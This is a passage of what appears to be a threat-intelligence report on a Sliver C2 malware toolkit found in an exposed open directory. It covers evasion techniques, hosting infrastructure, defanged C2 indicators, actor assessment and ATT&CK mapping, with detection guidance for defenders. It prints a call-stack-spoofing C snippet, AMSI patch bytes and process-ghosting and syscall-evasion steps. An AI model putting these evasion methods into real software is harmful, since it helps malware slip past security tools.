  <figcaption><em>Figure 8: Sliver C2 fallback configuration blob recovered from memory during dynamic analysis, the configuration data visible here corroborates the C2 endpoints, beacon interval, and operational parameters documented in Sliver-command.txt and build.log.</em></figcaption>
</figure>

Sleep masking is ScareCrow's. During the dormancy window the beacon's shellcode region is encrypted in memory, so memory scanners running during dormancy find no executable anonymous memory. The shellcode is decrypted only when active.

Call stack spoofing lives in `stack_spoof.C`. Outbound calls appear to originate from `BaseThreadInitThunk`, `RtlUserThreadStart`, or `Sleep`, all legitimate Windows call origins, so EDR call-chain inspection sees a plausible-looking stack.

There is no persistence, confirmed by behavioral sandbox analysis (zero registry writes by the sample) and by memory forensics (no persistence keys). Persistence is almost certainly an operator action taken interactively through the Sliver C2 channel after the first successful beacon rather than an automated one, and I hold that at 90 percent.

---

## 4. Evasion Techniques
{: .hl-tier-3}
{: .hl-tab-chain}

This section documents all 15 evasion techniques in the toolkit. Each technique includes implementation details, defender impact, and detection approach. Techniques are organized by implementation source.

### 4.1 Custom-Implemented Techniques

---

#### Technique 1: SysWhispers3 HalosGate Indirect Syscalls

> **Plain language:** Most security tools intercept communications between programs and the Windows operating system to detect suspicious behavior. This technique bypasses that interception entirely by talking directly to the Windows kernel (the core of the OS) using its internal numbered codes rather than the monitored communication channels. Security tools that rely solely on monitoring those channels are completely blind to what the malware is doing.

Implemented across `syscalls.C`, `syscalls.h` and `syscalls-asm.x64.asm`, this scores 9 out of 10 and is the highest-impact evasion in the toolkit. It maps to T1106 (Native API), and I hold it DEFINITE.




Three files implement HalosGate-style syscall resolution with MASM x64 assembly stubs, wrapping six NT functions:

- `Sw3NtAllocateVirtualMemory` (hash `0x007957369`)
- `Sw3NtProtectVirtualMemory` (hash `0x0018A1519`)
- `Sw3NtCreateThread` (hash `0x0BC15E6AB`)
- `Sw3NtWriteVirtualMemory` (hash `0x08E10F8FC`)
- `Sw3NtOpenProcess` (hash `0x0911B9A84`)
- `Sw3NtQueueApcThread` (hash `0x01B3DD70D`)

The runtime syscall resolution walks the PEB → LDR module list to locate `ntdll.dll` without calling `LoadLibrary` (no EDR visibility into this lookup). The `SC_Address()` function implements HalosGate neighbor-search: if the target NT function's opcodes are hooked (EDR has injected a `JMP`), it scans adjacent NT functions for an unhooked `syscall;ret` gadget and uses that address instead. This is the indirect syscall capability. The EDR's hook is never called, but the System Service Number (SSN) resolution survives function patching.

Hash seed: `SW3_SEED = 0x9DEA8D94` (ROR8-based rolling hash). Max syscall table entries: 600.

This matters because every process injection operation, allocating memory in sihost.exe, writing shellcode, changing memory permissions, creating a thread, bypasses EDR usermode hooks entirely. EDRs that rely solely on ntdll hook-based telemetry are blind to all six operations. Detection requires either (a) kernel-level ETW callbacks via the `Microsoft-Windows-Threat-Intelligence` provider (ETWti), (b) hardware-based monitoring such as Intel PT, or (c) memory scanning for the SysWhispers3 data structures.

**Detection approach:**

- The sorted syscall number lookup table (`SW3_SYSCALL_LIST`, up to 600 entries) is a distinctive in-memory artifact
- YARA hunting for `\x94\x8D\xEA\x9D` (hash seed `0x9DEA8D94`, little-endian) near a sorted array structure identifies SysWhispers3 across polymorphic builds
- EDRs with kernel-level ETW callbacks retain visibility: cannot be bypassed from usermode
- CrowdStrike Falcon, Palo Alto Cortex XDR, and SentinelOne implement kernel-mode syscall interception that detects call stacks with "ghost frames" (return addresses not pointing to known API entry points)

---

#### Technique 2: Call Stack Spoofing

Implemented in `stack_spoof.C`, scoring 7 out of 10 and mapping to T1055 (Process Injection, the behavioral-evasion subset). I hold it DEFINITE, confirmed from source.




**How it works:**

```c
PVOID legitFunctions[] = {
    GetProcAddress(hKernel32, "BaseThreadInitThunk"),
    GetProcAddress(hNtdll, "RtlUserThreadStart"),
    GetProcAddress(hKernel32, "Sleep"),
};
PVOID legitReturn = legitFunctions[rand() % 3];
PVOID* returnAddress = (PVOID*)_AddressOfReturnAddress();
*returnAddress = legitReturn;  // overwrite return address
((void(*)())targetFunction)();
*returnAddress = originalReturn;  // restore
```

Temporarily overwrites the caller's own return address on the stack with a randomly selected legitimate Windows function address before calling a target function. EDRs inspecting the call stack at the moment of the call see `BaseThreadInitThunk`, `RtlUserThreadStart`, or `Sleep` as the return site, not the malicious shellcode.

This matters because randomizing across three return addresses, rather than using one deterministic address, is a deliberate counter-measure against EDRs that fingerprint specific fake stack frames. Detection requires (a) memory-level call stack inspection that traces through the spoofed frames, (b) detecting `_AddressOfReturnAddress()` usage, an unusual self-modifying stack pattern, or (c) correlating that a function "called from Sleep" lacks the expected calling context for Sleep.

The implementation scope is narrow. It spoofs only the immediate return address, the terminal frame, rather than a full multi-frame call stack. More complete implementations, the Unwinder-based techniques, fabricate entire multi-frame stacks with plausible intermediate frames. EDRs that perform deep stack unwinding beyond the first frame can see through this single-frame spoof, which makes it capable but not state-of-the-art, consistent with the broader cybercrime-tier capability assessment.

**Detection approach:**

- Elastic Security Labs documents "ghost frame" detection via stack unwind analysis
- A function call appearing to originate from `Sleep` without the expected preceding Sleep call context is a high-confidence anomaly
- IBM X-Force documents behavioral detection of this pattern via reflective call stack analysis

---

#### Technique 3: String Obfuscation (XOR 0x42)

Implemented in `string_obf.C`, scoring 4 out of 10, and I hold it DEFINITE.



XOR key `0x42` applied byte-by-byte. Stack-allocated decode buffer (`_alloca`), no heap artifacts. Defeats static string scanners and YARA rules targeting plaintext IOC strings (C2 domains, API names, the sihost.exe injection target). Trivially reversible by any analyst using automated string extraction or manual XOR. The `_alloca` choice is the only technically notable element, deliberate forensic-evasion: heap-based memory forensics will not recover decoded strings.

---

#### Technique 4: VM and Sandbox Detection

Implemented in `vm_checks.C`, scoring 5 out of 10, and I hold it DEFINITE.



Two checks: CPU core count `< 2` → exit; system uptime `< 600,000 ms` (10 minutes) → exit. `GetTickCount` is dynamically resolved (absent from import table). The embedded Sliver canary `intezer.com` provides a third DNS-based check targeting the Intezer analysis platform specifically.

Behavioral sandboxes with environment simulation, including behavioral sandbox (ANY.RUN), Joe Sandbox, and Cuckoo with uptime patches, defeat the CPU and uptime checks. The canary domain check is more targeted. It names Intezer's analysis platform specifically and serves as a real-time sandbox/analyst detection mechanism. Any analyst VM resolving `intezer.com` through a corporate proxy may unintentionally trigger the abort condition.

---

#### Technique 5: Argument Spoofing (PEB Overwrite)

Implemented in `arg_spoof.C`, scoring 4 out of 10, and I hold it DEFINITE.



Hardcoded fake argument: `L"MicrosoftEdgeUpdate.exe --update-check --silent"`. Writes directly to PEB via GS segment register at offset 0x60. Every binary from this pipeline presents the same fake identity, a fixed string detectable once observed.

Effective against process-tree-based behavioral rules that alert on PowerShell spawning unexpected executables. Detectable by comparing the claimed process path (`MicrosoftEdgeUpdate.exe`) against the actual on-disk binary path (`%TEMP%\update.exe`). A path mismatch is a high-confidence indicator.

---

#### Technique 6: Heaven's Gate (32→64 Mode Switching)

> **Plain language:** Modern Windows is exclusively 64-bit, but many security tools monitor a specific translation layer used when 32-bit programs run on 64-bit systems. Heaven's Gate exploits this layer to switch execution modes in a way that some security tools do not monitor, allowing the malware to make low-level system calls that are invisible to certain detection products.

Implemented in `heavens_gate.asm` (451 bytes of source) and `heavens_gate.bin` (34 bytes compiled), scoring 6 out of 10. I hold it DEFINITE, with both source and compiled binary confirmed.



Position-independent NASM assembly using far return (`retf`) to transition from 32-bit (WOW64, CS=0x23) to 64-bit mode (CS=0x33), execute 64-bit code, and return to 32-bit (CS=0x23 via `retfq`). Uses `call`/`add` pattern for position-independent address calculation, no hardcoded addresses.

This toolkit contains **two** Heaven's Gate implementations: the standalone 34-byte stub (`heavens_gate.bin`) and a WOW64 path in `syscalls.C`. The standalone binary is a direct-injection artifact, suitable for injection into 32-bit target processes independently. This dual implementation suggests the attacker anticipated needing to target 32-bit processes in addition to the standard 64-bit sihost.exe.

Detection: Modern EDRs hook both 32-bit and 64-bit ntdll layers in WOW64 processes. Windows Control Flow Guard (CFG) on Windows 10/11 restricts jumps to native 64-bit code from 32-bit space. Historical malware using this technique: FinFisher, TrickBot, Qakbot.

---

#### Technique 7: Process Ghosting

> **Plain language:** Process Ghosting creates a program that runs in memory but has no corresponding file on disk that can be found and scanned. It works by writing the malicious code to a file marked for deletion, loading it into memory before the deletion completes, then letting the file disappear, leaving a running process with no on-disk evidence.

Implemented in `process_ghosting.c`, scoring 7 out of 10 and mapping to T1055.015 and T1070. I hold it MODERATE at 70 percent, because the source is fully implemented but dynamic execution was never confirmed with the C2 offline.




Five-step sequence:

1. Create temp file `%TEMP%\update.tmp` with `FILE_FLAG_DELETE_ON_CLOSE`
2. Write PE image to temp file
3. Mark for deletion via `SetFileInformationByHandle(FileDispositionInfo)`
4. `NtCreateSection(SEC_IMAGE)` while file is delete-pending
5. `NtCreateProcessEx` from section → process runs with no corresponding file on disk

The running process has no on-disk image, file-hash-based scanning fails entirely. EDR products that cross-reference process image paths see empty or ghost paths.

There is a critical implementation gap here. This implementation calls `NtCreateSection` and `NtCreateProcessEx` via `GetProcAddress` rather than through the SysWhispers3 direct syscall layer, so EDR hooks on those specific NT functions would fire and could detect the ghosting sequence. That is an architectural inconsistency in the attacker's evasion stack.

To detect it, the five-step sequence (Create, Write, DeletePending, Section, Process) is the signature. Microsoft Defender for Endpoint was updated to detect `NtCreateSection` on delete-pending files, SentinelOne uses behavioral AI to flag processes with no backing file on disk, and Windows 11 24H2 shipped targeted mitigations.

---

### 4.2 ScareCrow-Delegated Techniques (Stub Architecture)

These five modules contain empty function bodies that return `TRUE`. ScareCrow implements them natively during the loader wrapping phase. The stubs are a deliberate architectural choice, not incomplete work.

---

#### Technique 8: Module Stomping

Implemented as a stub in `module_stomp.C`, mapping to T1055.008. I hold it MODERATE at 65 percent, because the capability is present in the build configuration but the active mode was process hollowing (mode 0x04) rather than stomping (mode 0x0a).



ScareCrow loads a legitimate DLL (`clrjit.dll`, `wldp.dll`, or `xpsservices.dll` per ScareCrow defaults) and overwrites its memory with shellcode. The shellcode appears to execute from a trusted, signed DLL's address range, defeating memory-region-based detection rules that flag RWX anonymous memory. Detection: memory-to-disk comparison, in-memory DLL content that differs from the on-disk version is a high-fidelity indicator.

---

#### Technique 9: PPID Spoofing

Implemented as a stub in `ppid_spoof.C`, mapping to T1134.004. I hold it DEFINITE, because the hollow target was invisible in all three analysis sessions.



ScareCrow uses `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` at `CreateProcess` time. The process appears as a child of a legitimate Windows process, breaking behavioral rules that flag PowerShell spawning executables. Detection requires kernel-level ETW visibility capturing the true calling process context. Most consumer-grade EDRs without kernel callbacks can be deceived.

---

#### Technique 10: ETW Patching

> **Plain language:** Windows includes two built-in security reporting systems, ETW (Event Tracing for Windows) and AMSI (Antimalware Scan Interface), that many security products rely on to receive alerts about suspicious activity. This technique silences both by modifying them in memory at startup, causing them to stop reporting anything from the malicious process.

Implemented as the `PatchETW()` stub in `etw_amsi_patch.c`, mapping to T1685 (Indicator Blocking). I hold it HIGH, a ScareCrow-native capability confirmed by source documentation.



ScareCrow patches `EtwEventWrite` in the injected process's ntdll with `ret 0`. All ETW events from the injected process are silently discarded.

The critical nuance for defenders is that user-mode ETW patching affects only user-mode ETW providers. **Kernel-mode ETW providers (`Microsoft-Windows-Threat-Intelligence`, ETWti) continue to function regardless.** To detect it, a process such as sihost.exe post-injection that is active with network behavior but producing zero ETW telemetry is "ETW silent", a high-confidence anomaly. Elastic Security monitors for `VirtualProtect` calls on `ntdll.dll`, and ETWti `Event ID 7 (THREATINT_PROTECTVM_LOCAL)` fires when a process makes its own code section writable.

---

#### Technique 11: AMSI Patching

Implemented as the `PatchAMSI()` stub in `etw_amsi_patch.c`, mapping to T1685. I hold it HIGH, ScareCrow-native, though byte-level verification of the `AmsiScanBuffer` prologue was not completed before the C2 went offline.



ScareCrow patches `AmsiScanBuffer` prologue with `XOR RAX,RAX; RET` (bytes `48 31 C0 C3`). All AMSI scans in the injected process return "clean" without scanning. Note: the stager also bypasses AMSI via the `amsiInitFailed` reflection technique (Stage 1). Two distinct AMSI bypasses are active at different stages.

To detect it, the `XOR RAX,RAX; RET` pattern (`48 31 C0 C3`) on `AmsiScanBuffer` is heavily signatured. Microsoft Defender scans its own `amsi.dll` in memory for modifications, and Carbon Black uses behavioral rules to detect the `VirtualProtect` then `WriteProcessMemory` pattern on security DLLs. This specific patch is "effectively dead in highly-monitored environments" per security researchers, and its presence here is consistent with the cybercrime and less-sophisticated-operator hypothesis.

---

#### Technique 12: Sleep Masking

> **Plain language:** When the implant is idle between check-ins, it encrypts its own code in memory. Security tools scanning the computer's memory during this dormant period find only scrambled, unreadable data rather than recognizable malware code, making memory-based detection significantly harder.

Implemented as a stub in `sleep.mask.C`. I hold it HIGH at 85 percent, ScareCrow-native, with sleep masking confirmed active by process analysis.


During the effective 90-510 second dormancy window (300-second base, 70% jitter), ScareCrow encrypts the beacon's in-memory shellcode region. Memory scanners running during dormancy find no readable executable content in anonymous memory regions.

To detect it, the beacon transitions between readable and non-readable memory states on a regular interval, which periodic memory scanning will catch. Open-source beacon hunting tools such as Hunt-Sleeping-Beacons and BeaconHunter identify threads in `WaitReason = DelayExecution` with suspicious call stacks. The effective dormancy range, 90 to 510 seconds with 70% jitter, means memory scanning at under 90-second intervals would catch the beacon in its active state.

---

### 4.3 ScareCrow-Native Techniques

#### Technique 13: Entropy Normalization

Referenced in build.log Phase 3. ScareCrow randomizes the binary's entropy profile to avoid detection rules that flag high-entropy sections (a signature of encryption or packing). This defeats entropy-based detection heuristics without affecting functional behavior.

#### Technique 14: Timestamp Manipulation

Referenced in build.log Phase 3. ScareCrow modifies PE timestamps to appear as a legitimate build rather than a fresh compilation. The actual build timestamp (2026-02-14 15:01:23, from build.log) may differ from the PE header timestamp embedded in the binary.

#### Technique 15: Fraudulent Code Signing

Serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6`. Self-signed RSA-2048 impersonating `VMware, Inc.`. Applied during build Phase 2. Passes superficial trust checks on endpoints with permissive signing policies. Fails on endpoints with full chain-of-trust validation. The certificate is not chained to any CA in the Microsoft Trusted Root Store.

The `CA:TRUE` flag set on a code-signing certificate is a reliable detection indicator, legitimate code-signing certificates never carry this extension. It is an artifact of the scripted `openssl req -x509` command used to generate the certificate.

---

### Evasion Stack Summary


| Layer Targeted             | Techniques Applied                                                                                                                      | Defense Defeated                                                        |
| -------------------------- | --------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------- |
| Static file scanning       | String obfuscation (XOR 0x42), entropy normalization, polymorphic 2,558-chunk encoding, timestamp manipulation, fraudulent code signing | AV signature, YARA string rules, entropy detection, file age heuristics |
| Sandbox detonation         | VM checks (CPU < 2, uptime < 10 min), canary domain (intezer.com)                                                                       | Automated sandbox pipelines                                             |
| EDR API hook monitoring    | SysWhispers3 direct/indirect syscalls (6 NT functions)                                                                                  | EDR ntdll usermode hook telemetry                                       |
| Process tree analysis      | PPID spoofing                                                                                                                           | Behavioral rules on parent-child relationships                          |
| Command line inspection    | Argument spoofing (PEB overwrite)                                                                                                       | Process argument monitoring                                             |
| Memory region scanning     | Module stomping, sleep masking, process hollowing into signed process                                                                   | Memory-based YARA, RWX region detection                                 |
| Call stack inspection      | Call stack spoofing (3 randomized return addresses)                                                                                     | EDR call chain behavioral rules                                         |
| Process image verification | Process ghosting                                                                                                                        | File-hash-based process validation                                      |
| ETW telemetry              | ETW patching (ScareCrow, affects usermode ETW only)                                                                                    | ETW-consuming security tools (usermode only; kernel ETWti unaffected)   |
| AMSI content scanning      | AMSI patching (stager + ScareCrow loader)                                                                                               | AMSI-integrated AV/EDR for script content                               |


<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/sliver-open-directory/unrolled-shellcode-assembly-chain.png" | relative_url }}" alt="Disassembler view of the unrolled shellcode assembly chain showing the sequential per-chunk decryption call structure of the ScareCrow loader">
  <figcaption><em>Figure 9: The unrolled assembly chain inside the ScareCrow loader, the 2,558 sequential call instructions visible here are the hallmark of ScareCrow's polymorphic chunked encryption. Each call represents one ~451-byte encrypted shellcode segment being decoded in sequence.</em></figcaption>
</figure>

On realism, the 15-technique stack is layered but not impenetrable. Enterprise EDRs with kernel-level callbacks (ETWti, PsSetCreateProcessNotifyRoutine, hardware-assisted monitoring) retain visibility through most of these layers. The primary detection gap is for EDRs relying exclusively on usermode ntdll hook telemetry, which are effectively blind to the SysWhispers3-mediated process injection operations and will not observe ETW telemetry from the injected process.

---

## 5. Infrastructure and Build Pipeline
{: .hl-tier-2}
{: .hl-tab-timeline}

### 5.1 Hosting Provider: 1337 Services GmbH (AS210558)

I hold the bulletproof classification at HIGH, 90 percent, and the ASN identification as DEFINITE.


| Attribute           | Value                                                                    |
| ------------------- | ------------------------------------------------------------------------ |
| ASN                 | AS210558                                                                 |
| Registered name     | SERVICES-1337-GMBH                                                       |
| Registered address  | Ludwig-Erhard-Str. 18, 20459 Hamburg, Germany                            |
| Infrastructure      | Germany and Netherlands (primary); Poland, US, Canada (upstream peering) |
| IP prefix count     | 23 IPv4 prefixes, 3 IPv6 prefixes                                        |
| Domain count on ASN | ~2,152 domains across 889 IP addresses                                   |


The bulletproof classification is confirmed by the provider's own marketing. 1337 Services GmbH explicitly advertises "bulletproof VPS" services at x1337[.]cc, including "unmetered bandwidth, all ports open, included SMTP ports" and "unmetered IP spoofing enabled dedicated servers." Scamalytics rates the ASN as medium-to-high fraud risk with over 37% of traffic flagged as fraudulent or suspicious. Abuse.ch (ThreatFox) labels infrastructure from this ASN as under cybercriminal control, with a near-zero response rate to standard AbuseIPDB and DMCA abuse reports.

There is a law enforcement connection. Krebs on Security (February 2025) linked the co-founders of 1337 Services GmbH, Florian Marzahl ("FloraiN", former Cracked[.]to administrator) and Finn Grimpe ("Finndev", linked to Nulled[.]to), to the **StarkRDP** and **rdp.sh** services seized during **DOJ Operation Talent**, which targeted the Cracked[.]to and Nulled[.]to cybercrime forums. Those forums traffic in stolen credentials, malware, and hacking tools. Domain names were seized, and no criminal charges were filed specifically against the 1337 Services GmbH principals at the time of reporting.

At the network level, threat intelligence feeds flag AS210558 as presumptively malicious infrastructure, and all IPs in the 45[.]94[.]31[.]0/24 range should be treated accordingly.

The sources here are the IPinfo.io AS210558 record (Tier 1), PeeringDB AS210558 (Tier 1), Krebs on Security's "Who's Behind the Seized Forums 'Cracked' & 'Nulled'?" (Feb 2025, Tier 3, corroborated by DOJ records), x1337[.]cc as the provider's own marketing, and the Scamalytics assessment.

---

### 5.2 Build Server: 45[.]94[.]31[.]220

**Roles confirmed on this single IP:**

- **Build server**: automated pipeline executed here (from build.log)
- **Payload delivery server**: `hxxp[:]//45[.]94[.]31[.]220:8000/` served the entire workspace
- **C2 listener**: Sliver teamserver (ports 443, 8443); MODERATE confidence (70%), actual C2 may be on separate infrastructure if `mailuxe[.]net` resolves elsewhere

This single-server architecture is a significant OPSEC failure. All forensic evidence concentrates at one point. A single network block disrupts build, delivery, and C2 simultaneously.

**Services observed:**


| Port | Service                                        | Evidence                                                         |
| ---- | ---------------------------------------------- | ---------------------------------------------------------------- |
| 8000 | HTTP file server (Python http.server inferred) | stager.ps1 URL; open directory listing                           |
| 8080 | Open directory indexer/scanner                 | opendirectory.png (indexer already tagged files before analysis) |
| 443  | Sliver C2 listener (HTTPS/mTLS)                | build.log, Sliver-command.txt                                    |
| 8443 | Sliver C2 fallback                             | Sliver-command.txt                                               |


---

### 5.3 C2 Domains

`mailuxe[.]net` serves as both primary and fallback C2, on ports 443 and 8443. No prior malicious history was found in threat intelligence feeds at time of research (2026-02-28). Two competing hypotheses: (H1, more likely) newly registered/squatted domain, the domain co-locates on 45[.]94[.]31[.]220 alongside the bulletproof VPS build server, inconsistent with a legitimate business web presence; (H2) compromised legitimate domain. Passive DNS verification required to resolve. HIGH confidence of attacker control based on co-location and explicit build log reference.

`mailmassange[.]duckdns[.]org` is the backup C2, on port 443. It is a free, anonymous DuckDNS dynamic-DNS subdomain, requiring no registration. DuckDNS is among the most abused dynamic DNS services in malware campaigns, with documented use by APT28, APT29, Gamaredon, Scattered Spider, and multiple cybercrime operators. The backup domain provides C2 resilience: if `mailuxe[.]net` is sinkholed, the DuckDNS subdomain provides a fallback with a different infrastructure fingerprint. DuckDNS cooperates with law enforcement and maintains registration logs. The subdomain name `mailmassange` appears human-selected (low entropy) rather than algorithmically generated, consistent with a single operator.

---

### 5.4 Open Directory Exposure

> **Plain language:** The attacker's entire working environment (equivalent to leaving an unlocked office with all tools, blueprints, and materials visible) was accidentally made publicly accessible on the internet. This is an unusually significant intelligence windfall: most malware analysis works only from the finished product; this analysis had access to the manufacturing process itself.

What was exposed is 270 files across 69 subdirectories, totaling 144 MB. That includes:

- Full ScareCrow, Donut, and SysWhispers3 source repositories (as cloned from GitHub)
- 13 custom source modules (C/ASM/text)
- 3 compiled beacons (OneDriveSync.exe, Excel.exe, compressed.exe)
- 1 raw shellcode blob (encoded.bin, 19 MB)
- 3 certificate files including unencrypted private key
- Build log (build.log): the attacker's operational record
- Sliver C2 generation command (Sliver-command.txt): complete C2 configuration

**Exposure timeline:**

- `2026-02-14 15:01:23`: Build pipeline starts
- `2026-02-14 15:08:34+`: `OneDriveSync.exe` available at port 8000
- `2026-02-14 21:45`: Open directory indexed by third-party scanner at port 8080
- `~6.75 hours`: Elapsed time between build completion and discovery

**Intelligence value vs. typical open directory exposures:** Most documented cases yield compiled binaries. This exposure yielded source code (13 files), operational records, and an unencrypted private signing key, enabling implementation-level analysis unavailable from binary analysis alone. The pre-deployment timing means defensive action was possible before confirmed victim compromise.

---

## 6. Threat Actor Assessment
{: .hl-tier-2}
{: .hl-tab-attribution}

### UTA-2026-001 Designation

> **Note on UTA identifiers:** "UTA" stands for Unattributed Threat Actor. <a href="/actors/UTA-2026-001/">UTA-2026-001</a> is a tracking label The Hunters Ledger assigns to an actor I have observed but cannot yet link to a publicly named threat group. Other vendors and feeds will not use this label; it is specific to this publication. If later evidence ties the activity to a named actor, I will retire the label and update the report.

The threat actor is unknown, and I designate them **<a href="/actors/UTA-2026-001/">UTA-2026-001</a>**. I hold the distinct-actor judgment at MODERATE, 70 percent, and named attribution stays INSUFFICIENT, because research found no infrastructure overlap with any known named campaign.



```
Threat Actor: Unknown (UTA-2026-001)
Confidence: INSUFFICIENT for named attribution
  - Why this confidence: No infrastructure overlap with known named campaigns.
    mailuxe[.]net shows no prior malicious history. 1337 Services GmbH hosts
    thousands of domains. Build pipeline fingerprint (ScareCrow+Donut+SysWhispers3)
    is consistent with multiple independent operators using public tools.
  - What's missing: Passive DNS data for mailuxe[.]net; second sample with C1/C2
    characteristic overlap; victim reports; prior sighting of certificate serial
    659EEB5AA4A489FB238993AF259D23F057F6D6D6.
  - What would increase confidence: Infrastructure overlap with a named Tier 1/2
    reported campaign; same certificate serial in a previously attributed sample;
    victim reports identifying sector or targeting patterns.
```

### UTA Gate Assessment

**Gate 1, Minimum 3 distinctive characteristics (at least 2 technical/infrastructure):** PASSES


| Characteristic                                | Type                     | Evidence                     | Distinctiveness                                                                                                                                                                                                               |
| --------------------------------------------- | ------------------------ | ---------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **C1: Build pipeline fingerprint**            | TECHNICAL                | build.log + source composite | Go 1.24.2 + ScareCrow + Donut + SysWhispers3 with automated build script; UUID-named workspace (`/var/tmp/.cache-1f6a38a2-1771081283`); specific stub/implemented evasion module split not visible from binary analysis alone |
| **C2: Fraudulent certificate infrastructure** | INFRASTRUCTURE/TECHNICAL | cert.pem + key.pem           | Serial `659EEB5AA4A489FB238993AF259D23F057F6D6D6`; VMware/Redmond geographic mismatch; unencrypted private key left on serving infrastructure; CA:TRUE flag; collectively distinctive and trackable                           |
| **C3: Dual-beacon parallel delivery**         | CONTEXTUAL               | Directory listing; build.log | OneDriveSync.exe (background sync lure) + Excel.exe (user-lure) from same build pipeline; DuckDNS backup alongside registered domain; 2027 killswitch                                                                         |


Gate 2 is the B2 Admiralty threshold, and it passes. Source reliability is B, first-hand analysis of recovered attacker artifacts, and claim credibility is 2, with evidence consistent across build.log, source code, dynamic analysis, the certificate, and the directory listing. Combined that is B2, so both gates pass.

### Threat Category: Cybercrime (MODERATE: 75%)

The toolchain and operational behaviour are most consistent with a cybercrime operation, likely an access broker or post-access monetization model, at MODERATE confidence; the hosting provider and the dynamic-DNS service say nothing about who the operator is:


| Indicator                          | Assessment                                                                                                             |
| ---------------------------------- | ---------------------------------------------------------------------------------------------------------------------- |
| Sliver C2 (open-source)            | Commodity C2 widely used by cybercrime operators; consistent with post-Operation Morpheus migration from Cobalt Strike |
| 2027 killswitch                    | Planned multi-year campaign consistent with ransomware affiliate or access broker                                      |
| stager.ps1 skill gap               | Basic delivery against custom-built payload, consistent with access broker supplying stages to a toolkit builder     |
| No targeting indicators            | No victim sector, geography, or specific target evidence in artifacts                                                  |
| No espionage-specific capabilities | No credential dumping, data staging, or lateral movement tools in recovered non-Sliver artifacts                       |


**Competing hypotheses:**


| Hypothesis                                       | Likelihood     |
| ------------------------------------------------ | -------------- |
| H1: Cybercrime (access broker / initial access)  | MODERATE (75%) |
| H2: Financially motivated skilled criminal | MODERATE (20%) |
| H3: State-sponsored / APT using commodity tools  | LOW (5%)       |


**Threat Level: MEDIUM**, C2 offline; no confirmed victims; OPSEC failures suggest operator may not have deployed successfully; single-server architecture is a significant fragility. If the infrastructure was re-established after exposure, the same toolkit is operational with new IOCs. The 2027 killswitch indicates planned long-term use; re-deployment probability is HIGH.

**Post-Operation Morpheus Context (Stage 2 research finding):** Operation Morpheus (June 2024) disrupted 593 malicious Cobalt Strike servers across 27 countries, directly accelerating threat actor migration to Sliver and other open-source C2 frameworks. The use of Sliver here is consistent with the post-Morpheus landscape where cybercrime operators have consciously reduced Cobalt Strike exposure.

---

## 7. MITRE ATT&CK Mapping
{: .hl-tier-2}
{: .hl-tab-chain}


| Tactic               | Technique ID | Technique Name                               | Confidence     | Key Evidence                                                                                                                        |
| -------------------- | ------------ | -------------------------------------------- | -------------- | ----------------------------------------------------------------------------------------------------------------------------------- |
| Resource Development | T1587.002    | Code Signing Certificates                    | DEFINITE       | build.log Phase 2; cert.pem + key.pem recovered                                                                                     |
| Resource Development | T1588.002    | Obtain Capabilities: Tool                    | DEFINITE       | ScareCrow/, donut/, SysWhispers3/ repos on server; build.log Phase 1 git clone                                                      |
| Initial Access       | T1204.002    | User Execution: Malicious File               | MODERATE (65%) | Excel.exe lure filename implies user click; stager requires user or prior execution                                                 |
| Execution            | T1059.001    | PowerShell                                   | DEFINITE       | stager.ps1 source recovered; AMSI bypass + download + exec confirmed                                                                |
| Execution            | T1106        | Native API                                   | DEFINITE       | SysWhispers3 assembly stubs issue syscall instructions directly; confirmed disassembler                                             |
| Defense Evasion      | T1055.012    | Process Injection: Process Hollowing         | DEFINITE       | XZ mode byte 0x04; disassembly compare chain; hollowing handler dispatch confirmed; 3 sessions                                      |
| Defense Evasion      | T1055.015    | Process Injection: Process Ghosting          | MODERATE (70%) | process_ghosting.c fully implemented; dynamic execution not confirmed (C2 offline)                                                  |
| Defense Evasion      | T1055.008    | Process Injection: Module Stomping           | MODERATE (65%) | build.log declares capability; ScareCrow implements natively; active mode was hollowing                                             |
| Defense Evasion      | T1134.004    | Parent PID Spoofing                          | DEFINITE       | Hollow target invisible in behavioral sandbox; absent from memory forensics process-tree reconstruction; confirmed across independent analysis passes                                               |
| Defense Evasion      | T1036.005    | Masquerading: Match Legitimate Name/Location | DEFINITE       | Beacon as update.exe; signed as VMware, Inc. Code Signing                                                                           |
| Defense Evasion      | T1036        | Masquerading (PEB CommandLine)               | HIGH           | arg_spoof.C: PEB CommandLine overwritten to MicrosoftEdgeUpdate.exe identity                                                        |
| Defense Evasion      | T1027.002    | Software Packing                             | DEFINITE       | UPX 5.0.2 (compressed.exe); ScareCrow 2,558-chunk polymorphic encoding (OneDriveSync.exe)                                           |
| Defense Evasion      | T1027.008    | Stripped Payloads                            | DEFINITE       | --skip-symbols in Sliver-command.txt; -trimpath=true in build flags                                                                 |
| Defense Evasion      | T1027.013    | Encrypted/Encoded File                       | DEFINITE       | AES-128-CTR Donut instance encryption; XOR 0x42 string encoding                                                                     |
| Defense Evasion      | T1140        | Deobfuscate/Decode Files or Information      | DEFINITE       | Runtime XOR decoding (stack-allocated); Donut AES bootstrap at RIP base+0x59 confirmed                                              |
| Defense Evasion      | T1497.001    | System Checks                                | DEFINITE       | vm_checks.C: dwNumberOfProcessors < 2 → exit; GetTickCount() < 600000 → exit                                                        |
| Defense Evasion      | T1497.003    | Time-Based Evasion                           | DEFINITE       | GetTickCount uptime check; 70% jitter on 300s base callback (effective 90-510s window)                                              |
| Defense Evasion      | T1553.002    | Code Signing                                 | DEFINITE       | cert.pem serial 659EEB5AA4A489FB238993AF259D23F057F6D6D6; self-signed; applied to binaries                                          |
| Defense Impairment      | T1685    | Disable or Modify Tools                      | DEFINITE       | stager: amsiInitFailed reflection; Set-MpPreference disable; ScareCrow: ETW + AMSI patches                                          |
| Defense Evasion      | T1620        | Reflective Code Loading                      | DEFINITE       | 18.4 MB PRV region; Donut RIP at base+0x59; Sliver PE never written to disk                                                         |
| Defense Evasion      | T1070        | Indicator Removal                            | MODERATE (65%) | process_ghosting.c FILE_FLAG_DELETE_ON_CLOSE; temp file deleted before process visible                                              |
| Discovery            | T1082        | System Information Discovery                 | DEFINITE       | vm_checks.C GetSystemInfo() for dwNumberOfProcessors                                                                                |
| Discovery            | T1057        | Process Discovery                            | MODERATE (60%) | ppid_spoof.C includes tlhelp32.h; PPID spoofing requires process enumeration                                                        |
